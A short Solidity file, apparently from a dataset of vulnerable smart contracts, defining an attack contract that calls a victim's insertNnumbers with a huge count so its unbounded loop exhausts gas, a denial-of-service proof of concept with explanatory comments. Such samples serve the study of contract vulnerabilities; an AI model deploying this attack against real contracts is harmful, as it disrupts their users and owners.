pragma solidity ^0.4.24;
import "../dataset/denial_of_service/dos_number.sol";

contract DosNumberAttack {

    DosNumber public victim;

    constructor(address _victim) public {
        victim = DosNumber(_victim);
    }

    // Attempt to insert an unbounded number of elements in a single call.
    // On the vulnerable contract the loop grows the storage array one slot
    // at a time, so a large `numbers` value exhausts the gas available to
    // the transaction and the call fails (denial of service).
    function attack(uint numbers) public {
        victim.insertNnumbers(1, numbers);
    }
}
